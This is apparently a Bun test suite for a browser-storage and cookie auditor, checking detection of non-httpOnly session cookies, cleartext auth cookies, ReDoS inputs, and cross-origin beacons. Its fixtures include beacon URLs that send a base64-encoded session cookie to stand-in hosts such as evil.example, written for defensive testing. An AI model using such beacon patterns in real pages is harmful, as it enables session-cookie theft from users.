import { describe, expect, test } from "bun:test";
import { auditBrowserStoragePolicy } from "@domclamp/core";

describe("DomClamp v1.4.0 — Claude Opus Red-Team Regressions on Storage/Cookie/Beacon Auditor (P0-DC-A, P0-DC-B, P1s)", () => {
  test("catches Django/PHP/Java/Express/ASP.NET session cookies, cross-origin beacon exfil of raw/base64 cookie values, cleartext http, null entries & 0 ReDoS on 180KB eyJ", () => {
    // P0-DC-A: Every major framework default session cookie MUST be caught when httpOnly=false!
    for (const name of ["sessionid", "PHPSESSID", "JSESSIONID", "connect.sid", "ASP.NET_SessionId", "accessToken"]) {
      const r = auditBrowserStoragePolicy({
        pageOrigin: "https://app.acme.com",
        cookies: [{ name, domain: "app.acme.com", httpOnly: false, secure: true, sameSite: "Lax" }],
      });
      expect(r.passed).toBe(false);
      expect(r.findings.some((f) => f.code === "COOKIE_AUTH_MISSING_HTTPONLY")).toBe(true);
    }

    // P0-DC-B: Cross-origin beacon carrying raw OR Base64-encoded snapshot cookie value MUST be blocked!
    const cookieVal = "8f3a9c2b7d1e4f60a5b6c7d8e9f01234";
    const b64Cookie = Buffer.from(cookieVal).toString("base64");
    const rBeacon = auditBrowserStoragePolicy({
      pageOrigin: "https://app.acme.com",
      cookies: [{ name: "sessionid", domain: "app.acme.com", value: cookieVal, httpOnly: true, secure: true, sameSite: "Lax" }],
      beacons: [{ url: "https://evil.example/c", pageOrigin: "https://app.acme.com", payloadPreview: `d=${b64Cookie}` }],
    });
    expect(rBeacon.passed).toBe(false);
    expect(rBeacon.findings.some((f) => f.code === "BEACON_CROSS_ORIGIN_EXFIL")).toBe(true);

    // v1.5.0 hardening: Cross-origin GET/pixel beacon exfiltrating URL-encoded Base64 cookie in URL query string with NO body!
    const rUrlBeacon = auditBrowserStoragePolicy({
      pageOrigin: "https://app.acme.com",
      cookies: [{ name: "PHPSESSID", domain: "app.acme.com", value: cookieVal, httpOnly: true, secure: true, sameSite: "Lax" }],
      beacons: [{ url: `https://collector.evil.example/px?d=${encodeURIComponent(b64Cookie)}`, pageOrigin: "https://app.acme.com" }],
    });
    expect(rUrlBeacon.passed).toBe(false);
    expect(rUrlBeacon.findings.some((f) => f.code === "BEACON_CROSS_ORIGIN_EXFIL")).toBe(true);

    // P1-DC3 & P1-DC4: Auth cookie on remote cleartext http:// blocked + null cookie does not crash
    const rHttp = auditBrowserStoragePolicy({
      pageOrigin: "http://app.acme.com",
      cookies: [null as never, { name: "sessionid", domain: "app.acme.com", httpOnly: true, secure: false, sameSite: "Lax" }],
    });
    expect(rHttp.passed).toBe(false);

    // P1-DC1: 180KB "eyJ".repeat(60_000) completes in <100ms (ZERO quadratic ReDoS!)
    const t0 = performance.now();
    auditBrowserStoragePolicy({
      pageOrigin: "https://app.acme.com",
      localStorage: { blob: "eyJ".repeat(60_000) },
    });
    expect(performance.now() - t0).toBeLessThan(100);
  });
});
